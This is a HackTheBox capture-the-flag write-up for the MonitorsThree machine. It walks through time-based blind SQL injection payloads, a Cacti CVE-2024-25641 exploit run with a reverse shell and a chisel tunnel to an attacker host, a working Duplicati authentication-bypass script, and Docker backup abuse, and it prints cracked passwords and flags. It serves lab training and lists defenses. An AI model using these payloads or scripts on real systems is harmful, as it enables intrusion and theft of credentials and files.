---
tags:
  - CTF
  - HackTheBox
  - writeup
  - sqli
  - time-based-blind
  - sqlmap
  - cacti
  - cve-2024-25641
  - rce
  - bcrypt
  - duplicati
  - auth-bypass
  - docker
  - linux-privesc
  - backup-abuse
  - vhost-discovery
difficulty: Medium
platform: HackTheBox
date: 2026-05-13
status: Pwned ✅
flags:
  user: 54589284ed6051dd41f995a476788093
  root: 509dfed8a14e1eee7bba9d1ab99b33c2
---

# MonitorsThree — HackTheBox

## Summary

MonitorsThree is a medium-difficulty Linux box featuring a PHP/nginx web application for a networking company. The forgot-password endpoint is vulnerable to time-based blind SQL injection, exploited with sqlmap to recover credentials including `admin:greencacti2001`. A Cacti 1.2.26 subdomain accepts those credentials and is vulnerable to CVE-2024-25641 (authenticated arbitrary file write via package import), yielding a foothold as `www-data`. Cacti's database config exposes MySQL credentials; querying the `user_auth` table retrieves `marcus`'s bcrypt hash, which cracks to `12345678910`. SSH requires key auth, so the path pivots to a Duplicati 2.0.8.1 instance on localhost:8200. Duplicati's server-passphrase is readable from a world-readable SQLite, enabling an authentication bypass (CVE-style auth flaw from GitHub issue #5197). As the Duplicati server runs as root inside Docker with the host filesystem mounted at `/source/`, creating backup jobs targeting `/source/root/` and `/source/home/marcus/` and restoring the dblock zips from `/opt/backups/` yields both flags without ever obtaining a shell as marcus or root.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `54589284ed6051dd41f995a476788093` |
| Root flag | `509dfed8a14e1eee7bba9d1ab99b33c2` |

---

## Enumeration

```bash
mkdir -p ~/ctf/monitorsthree && cd ~/ctf/monitorsthree
echo "10.129.231.115 monitorsthree.htb" | sudo tee -a /etc/hosts

sudo nmap -sCV -T4 --open -oN nmap-initial.txt monitorsthree.htb
# 22/tcp open  ssh   OpenSSH 8.9p1 Ubuntu 3ubuntu0.10
# 80/tcp open  http  nginx 1.18.0 (Ubuntu)
# Page title: MonitorsThree - Networking Solutions

sudo nmap -p- -T4 --min-rate 2000 --open -oN nmap-allports.txt monitorsthree.htb
# Same: 22 + 80 only
```

Web recon — index pulls `/login.php` in the nav. Forgot-password endpoint at `/forgot_password.php`. Admin directory at `/admin/` returns 403 (exists, not browsable).

Vhost discovery:

```bash
ffuf -u http://monitorsthree.htb/ \
  -H "Host: FUZZ.monitorsthree.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -t 50 -fs 13560
# cacti    [Status: 302, Size: 0]
```

```bash
sudo sed -i 's/monitorsthree.htb/monitorsthree.htb cacti.monitorsthree.htb/' /etc/hosts
curl -sL http://cacti.monitorsthree.htb/cacti/ | grep -iE 'version|cacti[- ][0-9]'
# Version 1.2.26 | (c) 2004-2026 - The Cacti Group
```

---

## Step 1 — Time-Based Blind SQLi on `/forgot_password.php`

Manual confirmation — the endpoint returns empty body on POST regardless of input. Status code stays 302. Side channel is purely timing.

```bash
URL="http://monitorsthree.htb/forgot_password.php"

# Baseline: ~0.13s
time curl -s -X POST "$URL" --data-urlencode "username=admin" -o /dev/null

# Delay of ~5s confirms injection
time curl -s -X POST "$URL" --data-urlencode "username=admin' AND SLEEP(5)-- -" -o /dev/null

# OR variant: 20s = SLEEP fires ~4 times (once per row in users table)
time curl -s -X POST "$URL" --data-urlencode "username=x' OR SLEEP(5)-- -" -o /dev/null

# Control: no delay
time curl -s -X POST "$URL" --data-urlencode "username=x' AND 1=0 AND SLEEP(5)-- -" -o /dev/null
```

> [!important] **OR SLEEP Duration Reveals Row Count**
> When SLEEP fires once per matching row, the total delay divided by the SLEEP value gives the approximate row count. 20 seconds at 5-second SLEEP = approximately 4 rows in the users table.

sqlmap extraction:

```bash
sqlmap -u "http://monitorsthree.htb/forgot_password.php" \
  --data="username=admin" \
  --technique=T --batch --threads=5 --dbms=mysql \
  -D monitorsthree_db -T users -C username,password --dump
```

```
app_user@localhost — not DBA
Database: monitorsthree_db
Table: users (4 rows)
username: janderson  password: 1e68b6eb86b45f6d92f8f292428f77ac  (MD5, NOT IN rockyou)
username: admin      password: 31a181c8372e3afc59dab863430610e8  (MD5)
```

> [!warning] **Time-Based SQLi is Slow — Run Targeted Queries**
> Full column enumeration at 3-5 seconds per character takes 60+ minutes. Skip `--columns` and go straight to `-C username,password --dump` once the target table is identified. Use `--sql-query "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'"` for schema inspection in a single extraction if needed.

Hash cracking:

```bash
# janderson: uncrackable — not in rockyou even with best64 or rockyou-30000 rules
# admin: cracks immediately with plain rockyou
hashcat -m 0 admin_hash.txt rockyou.txt
# 31a181c8372e3afc59dab863430610e8:greencacti2001
```

> [!note] **Not All Hashes in the Same Table Are Crackable**
> The admin account had a deliberately weak password (`greencacti2001`). The janderson account had a genuinely strong MD5 that survived 430 billion rockyou+rule candidates. In a multi-user table, focus on cracking high-privilege accounts first.

---

## Step 2 — Cacti CVE-2024-25641 → Foothold

CVE-2024-25641: authenticated arbitrary file write in Cacti's Package Import feature. The `import_package()` function blindly trusts filenames and content from the uploaded XML, writing them to the Cacti base path. Affects versions prior to 1.2.27.

```bash
git clone https://github.com/D3Ext/CVE-2024-25641 cacti-poc
cd cacti-poc
pip install -r requirements.txt --break-system-packages

# Listener
rlwrap nc -lnvp 4444

# Exploit
python3 exploit.py \
  --url http://cacti.monitorsthree.htb/cacti/ \
  --user admin \
  --password 'greencacti2001' \
  --lhost <ATTACKER_IP> \
  --lport 4444
```

Shell lands as `www-data`. TTY upgrade:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
# Enter
export TERM=xterm
```

> [!tip] **TTY Upgrade: One Line at a Time**
> Paste `python3 -c 'import pty;pty.spawn("/bin/bash")'` and wait for the prompt before pressing Ctrl-Z. Then paste `stty raw -echo; fg` and press Enter once — no visible output is expected. Pasting all commands at once queues them into wrong shell stages.

---

## Step 3 — Cacti DB Creds → Marcus Hash

```bash
cat /var/www/html/cacti/include/config.php
# $database_username = 'cactiuser';
# $database_password = 'cactiuser';
# $database_default  = 'cacti';

mysql -u cactiuser -pcactiuser cacti \
  -e "SELECT id, username, password, full_name FROM user_auth;"
```

```
| 1 | admin  | $2y$10$tjPSsSP6UovL3OTNeam4Oe24TSRuSRRApmqf5vPinSer3mDuyG90G | Administrator |
| 3 | guest  | $2y$10$SO8woUvjSFMr1CDo8O3cz.S6uJoqLaTe6/mvIcUuXzKsATo77nLHu | Guest Account |
| 4 | marcus | $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK | Marcus        |
```

Crack marcus's bcrypt:

```bash
# hashcat mode 3200 = bcrypt $2*$
hashcat -m 3200 marcus_hash.txt rockyou.txt
# $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK:12345678910
```

SSH attempt fails — server requires key auth:

```bash
ssh marcus@monitorsthree.htb
# marcus@monitorsthree.htb: Permission denied (publickey).
```

---

## Step 4 — Duplicati Auth Bypass

Local port enumeration from the www-data shell:

```bash
ss -tlnp
# 127.0.0.1:8200   → Duplicati (Server: Tiny WebServer, Set-Cookie: xsrf-token)
# 0.0.0.0:8084     → mono/xsp4 (different app, not Duplicati)
```

Duplicati 2.0.8.1 is running at `127.0.0.1:8200`. The login page requires a single shared password. The real password (`MonitorsThreeDuplicatiBackupPassword2024`) is hardcoded in a Python CLI script in root's home — but we didn't know that yet. Alternative: use the server-passphrase bypass from GitHub issue #5197.

The `Duplicati-server.sqlite` is world-readable:

```bash
ls -la /opt/duplicati/config/
# -rw-r--r-- 1 root root 90112 Duplicati-server.sqlite

python3 -c "
import sqlite3
conn = sqlite3.connect('/opt/duplicati/config/Duplicati-server.sqlite')
c = conn.cursor()
for row in c.execute(\"SELECT name, value FROM Option WHERE name LIKE '%passphrase%' OR name LIKE '%salt%'\"):
    print(row)
"
# ('server-passphrase', 'Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=')
# ('server-passphrase-salt', 'xTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I=')
```

Set up chisel tunnel from Kali:

```bash
# Kali
chisel server --reverse -p 9999

# Target (via www-data shell)
/tmp/chisel client <ATTACKER_IP>:9999 R:8200:127.0.0.1:8200 &
```

Auth bypass script (GitHub issue #5197):

```python
#!/usr/bin/env python3
"""
Duplicati 2.0.8.1 auth bypass via server-passphrase.
The login validates saltedpwd = sha256(salt + password). The bug: the
server-passphrase value is accepted as an alternative saltedpwd without
knowing the actual password. Credential = sha256(nonce || server_passphrase).
"""
import requests, hashlib, base64, urllib.parse, json

BASE = "http://localhost:8200"
SERVER_PASSPHRASE_B64 = "Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho="

def pj(r):
    return json.loads(r.content.decode("utf-8-sig"))

s = requests.Session()

# Step 1: get a fresh nonce (from response body — clean base64)
r = s.post(f"{BASE}/login.cgi", data={"get-nonce":"1"})
nonce_b64 = pj(r)["Nonce"]

# Step 2: compute noncedpwd = base64(sha256(nonce_bytes + passphrase_bytes))
nonce_bytes = base64.b64decode(nonce_b64)
passphrase_bytes = base64.b64decode(SERVER_PASSPHRASE_B64)
noncedpwd = base64.b64encode(hashlib.sha256(nonce_bytes + passphrase_bytes).digest()).decode()

# Step 3: submit
r = s.post(f"{BASE}/login.cgi", data={"password": noncedpwd})
print(pj(r))  # {"Status": "OK"}

# Step 4: all subsequent calls need X-XSRF-Token header
x = urllib.parse.unquote(s.cookies["xsrf-token"])
```

> [!important] **Duplicati Responses Have UTF-8 BOM**
> `response.json()` fails with `JSONDecodeError: Unexpected UTF-8 BOM`. Always use `json.loads(r.content.decode("utf-8-sig"))` instead. The `utf-8-sig` codec handles BOM-prefixed and non-BOM responses transparently.

> [!warning] **xsrf-token Cookie Is URL-Encoded**
> When reading the `xsrf-token` cookie value for the `X-XSRF-Token` request header, apply `urllib.parse.unquote()` first. The raw cookie value has `%2F` instead of `/` and similar encodings that cause auth failures.

---

## Step 5 — Duplicati Backup Abuse → Flags

Duplicati runs as root inside Docker. The host filesystem is mounted as `/source/` in the container. Verified by comparing:

- Existing Cacti backup: `Sources: ["/source/var/www/html/cacti/"]` → files exist at `/var/www/html/cacti/` on host ✓
- Existing Cacti backup: `TargetURL: "file:///source/opt/backups/cacti/"` → files visible at `/opt/backups/cacti/` on host ✓
- Backup config: `DBPath: "/config/FNFEXQICDH.sqlite"` → actual path `/opt/duplicati/config/FNFEXQICDH.sqlite` on host

So: container `/source/` = host `/`, and container `/config/` = host `/opt/duplicati/config/`.

Create and trigger a backup of `/root/`:

```python
cfg = {
    "Backup": {
        "Name": "RootDump",
        "Tags": [],
        "TargetURL": "file:///source/opt/backups/root_dump/",
        "Sources": ["/source/root/"],
        "Settings": [
            {"Filter":"","Name":"encryption-module","Value":"","Argument":None},
            {"Filter":"","Name":"compression-module","Value":"zip","Argument":None},
            {"Filter":"","Name":"dblock-size","Value":"50mb","Argument":None},
            {"Filter":"","Name":"--no-encryption","Value":"true","Argument":None}
        ],
        "Filters":[], "Metadata":{}, "IsTemporary":False
    },
    "Schedule": None
}
r = api("POST", "/api/v1/backups", json=cfg)
bid = pj(r)["ID"]
api("POST", f"/api/v1/backup/{bid}/run")
```

After ~8 seconds, `/opt/backups/root_dump/` appears on host. Extract:

```bash
cd /tmp && mkdir root_extract && cd root_extract
cp /opt/backups/root_dump/*.dblock.zip .
mkdir chunks && cd chunks
unzip -q ../duplicati-*.dblock.zip

# Root flag is 33 bytes (32 hex chars + newline)
find . -size 33c -exec cat {} \;
# 509dfed8a14e1eee7bba9d1ab99b33c2

# Root's home also contains the Duplicati CLI script with hardcoded password
cat "7LTjFuNcrdzu_Hfi1iaACCZBvdU5W5eOzaryVs9bCx0="
# password = "MonitorsThreeDuplicatiBackupPassword2024"
```

Same pattern for user flag:

```bash
# Create backup of /home/marcus/
# TargetURL: "file:///source/opt/backups/marcus_dump/"
# Sources:   ["/source/home/marcus/"]
# ... trigger and wait ...

cd /tmp/marcus_extract
find . -size 33c -exec cat {} \;
# 54589284ed6051dd41f995a476788093
```

---

## Attack Chain Summary

```
Port 80 — MonitorsThree networking site
  → /forgot_password.php — time-based blind SQLi (MariaDB, single-quote string context)
  → sqlmap: admin:greencacti2001 (MD5, cracks against rockyou)
  → janderson hash: uncrackable (not in rockyou + rockyou-30000 combined)

Vhost enumeration → cacti.monitorsthree.htb
  → Cacti 1.2.26 — CVE-2024-25641 (authenticated package import RCE)
  → Reverse shell as www-data

www-data → /var/www/html/cacti/include/config.php
  → MySQL creds: cactiuser:cactiuser
  → cacti.user_auth: marcus bcrypt hash → crack: 12345678910
  → SSH: permission denied (publickey only)

ss -tlnp → 127.0.0.1:8200 (Duplicati 2.0.8.1)
  → /opt/duplicati/config/Duplicati-server.sqlite (world-readable)
  → server-passphrase extracted → auth bypass (GitHub issue #5197)
  → chisel reverse tunnel: localhost:8200 accessible from Kali

Duplicati runs as root in Docker, host / mounted as /source/
  → Create backup job: Sources=["/source/root/"] → TargetURL="file:///source/opt/backups/root_dump/"
  → dblock extracted → root flag: 509dfed8a14e1eee7bba9d1ab99b33c2
  → Bonus: hardcoded Duplicati password in root's Duplicati CLI script

  → Create backup job: Sources=["/source/home/marcus/"] → TargetURL="file:///source/opt/backups/marcus_dump/"
  → dblock extracted → user flag: 54589284ed6051dd41f995a476788093
```

---

## Key Concepts

**Time-Based Blind SQL Injection — Empty Response Bodies**

When the HTTP response body is always empty regardless of injection result, the only side channel is timing. The `OR SLEEP(n)` variant is particularly revealing: when it fires per row, the total delay divided by the sleep duration gives an approximate row count. This disambiguates "table is empty" from "your username doesn't exist." The `AND SLEEP(n)-- -` variant only fires when the preceding condition is true, making it conditional on user existence.

**Duplicati Server-Passphrase Authentication Bypass**

Duplicati's login flow involves: (1) client requests a nonce, (2) client computes `saltedpwd = sha256(salt + password)`, (3) client computes `noncedpwd = sha256(nonce + saltedpwd)`, (4) server verifies. The flaw: the server also accepts the `server-passphrase` database value as a valid `saltedpwd`. Since `Duplicati-server.sqlite` is often world-readable, anyone with filesystem access can reconstruct a valid login token without knowing the actual password. The `server-passphrase` is the raw entropy used during initial Duplicati setup.

**Docker Volume Mount as a Privilege Escalation Primitive**

When a Docker container runs as root and mounts the host filesystem (e.g., `/ -> /source`), any process inside the container that can write files to `/source/...` effectively has root write access to the host filesystem. Duplicati's backup and restore features are exactly such processes. Creating a backup job targeting `/source/root/` reads host root's files; setting the target to `/source/opt/backups/...` writes them to a host path readable by the www-data shell.

**CVE-2024-25641 — Cacti Package Import RCE**

The `import_package()` function in Cacti before 1.2.27 trusts filenames and content from an uploaded `.xml.gz` archive. An attacker with "Import Templates" permission can upload a crafted package that writes arbitrary PHP into the Cacti resource directory. The uploaded PHP is then directly accessible via HTTP, yielding remote code execution. The malicious package must be a gzip-compressed XML with a valid RSA signature, which the exploit generates locally using Python's `cryptography` library.

**Duplicati dblock Format — Unencrypted Chunk Extraction**

When Duplicati is configured with `--no-encryption=true`, the `.dblock.zip` files are standard zip archives containing content-addressed chunks named by SHA-256 hash. Each chunk holds raw file content (not compressed by default when using the zip compression module). The `.dlist.zip` contains a `filelist.json` mapping paths to chunk hashes. With no encryption, simply unzipping the dblock and examining chunks by size is sufficient — a 33-byte chunk on a Linux target is almost certainly a CTF flag (32 hex chars + newline).

---

## Detection / Defense

| Control | What It Prevents |
|---|---|
| Parameterized queries on all user inputs including password-reset fields | The SQLi foothold entirely |
| Rate-limiting and CAPTCHA on forgot-password endpoint | Automated time-based extraction via sqlmap |
| Keep Cacti patched to 1.2.27+ | CVE-2024-25641 arbitrary file write |
| Restrict "Import Templates" permission to admin-only accounts | Limits blast radius even on unpatched Cacti |
| Set `Duplicati-server.sqlite` to mode 600 | Prevents server-passphrase extraction by non-root users |
| Set a strong unique Duplicati password; don't hardcode it in scripts | Eliminates credential recovery from root's home |
| Run Duplicati as a dedicated low-privilege user, not root | Limits what Duplicati can read/write on host |
| Avoid mounting host `/` into containers; use specific volume mounts | Eliminates the "backup as root filesystem read" primitive |
| Monitor for new Duplicati backup job creation via API | Detects backup abuse after container compromise |

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| Cracking `janderson`'s MD5 hash | Not in rockyou even with rockyou-30000 rules (430B candidates). Likely a deliberately strong password. |
| SSH with `marcus:12345678910` | Server requires key auth only (`Permission denied (publickey)`) |
| Docker socket access as www-data | Socket is `root:docker` mode 660; www-data is not in the docker group |
| Setting TargetURL to `file:///tmp/marcus_backup/` | Host `/tmp/` is not bind-mounted into the Duplicati container; `/tmp/` inside container ≠ `/tmp/` on host |
| PUT to `/api/v1/backup/{id}` with `data["data"]` envelope | Duplicati's PUT expects the unwrapped Backup object, not the GET response envelope; passing the full GET structure broke backup 16 |
| Username-as-salt hashcat modes (10, 20) | Salt is not the username |
| Assuming Duplicati is on port 8084 (mono process) | Port 8084 runs xsp4 (ASP.NET host); actual Duplicati is on 8200 |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning, service detection |
| `ffuf` | Vhost discovery |
| `gobuster` | Directory enumeration |
| `sqlmap` | Time-based blind SQLi extraction |
| `curl` | HTTP probing, manual SQLi verification |
| `hashcat` | MD5 and bcrypt hash cracking |
| `D3Ext/CVE-2024-25641` (PoC) | Cacti authenticated RCE |
| `nc` / `rlwrap` | Reverse shell listener |
| `chisel` | TCP tunnel for Duplicati access |
| `python3` (requests) | Duplicati API auth bypass + backup job management |
| `sqlite3` / Python sqlite3 | Server-passphrase extraction from Duplicati SQLite |
| `unzip` | dblock chunk extraction |

---

## Lessons Learned

1. **The correct destination path matters in Docker volume environments.** When Duplicati is running in Docker, `file:///tmp/foo` means the container's `/tmp/`, not the host's. Infer the correct host-visible path from the existing backup configuration — if the Cacti backup used `file:///source/opt/backups/cacti/` and that maps to host `/opt/backups/cacti/`, mirror that pattern exactly.

2. **SQLi timing variance is real — trust the statistical model.** The `OR SLEEP(n)` probe returned 20 seconds (4 × SLEEP(5)) on first manual test. But sqlmap spent 16+ minutes building its statistical baseline. Network jitter on VPN connections makes time-based injection unreliable at the 1-second level; letting sqlmap auto-tune its delay (from 5s down to 1s then back up to 5s as jitter hit) is correct behavior, not a problem.

3. **Not every hash in a user table is equally crackable — target the admin account.** `janderson`'s MD5 survived 430B candidates. `admin`'s MD5 cracked in 1 second on rockyou. In multi-user tables, attempt the most likely privileged account (`admin`, `administrator`, `root`) first.

4. **Read Duplicati's API response envelope carefully.** GET and POST endpoints return different shapes. GET `/api/v1/backup/{id}` returns `{"success": true, "data": {...}}`. POST `/api/v1/backups` returns `{"status": "OK", "ID": "16"}`. Trying to PUT the GET envelope back broke the backup record. Always read what you're actually getting before passing it forward.

5. **World-readable SQLite files next to sensitive services are as dangerous as world-readable credential files.** The Duplicati server-passphrase bypass requires filesystem access to read the SQLite — which www-data had because the file was 644. File permissions on service configuration databases should be as restrictive as the credentials they protect.

---

## Note on Intended Path

The HTB "About" page describes: cracked password → SSH private keys → SSH access → user flag → Duplicati → root. Our path diverged significantly:

- We used the **Duplicati server-passphrase bypass** (GitHub issue #5197) rather than finding the hardcoded password (`MonitorsThreeDuplicatiBackupPassword2024`) in root's home Python script
- We obtained **both flags directly from dblock archives** rather than recovering marcus's SSH private key and SSHing in
- We never achieved an interactive shell as marcus or root

The intended user path almost certainly involves restoring the existing Cacti backup or a backup of marcus's home to recover his `.ssh/id_rsa`, then SSHing in as marcus. Our alternative path (backup of `/root/` directly) was likely unintended but demonstrates the same core primitive: Duplicati running as root in Docker with host filesystem access is equivalent to arbitrary root file read.

---

*HackTheBox — MonitorsThree | Pwned*
*Total time: ~3h 23m | Start: 18:53 UTC | End: 22:16 UTC*
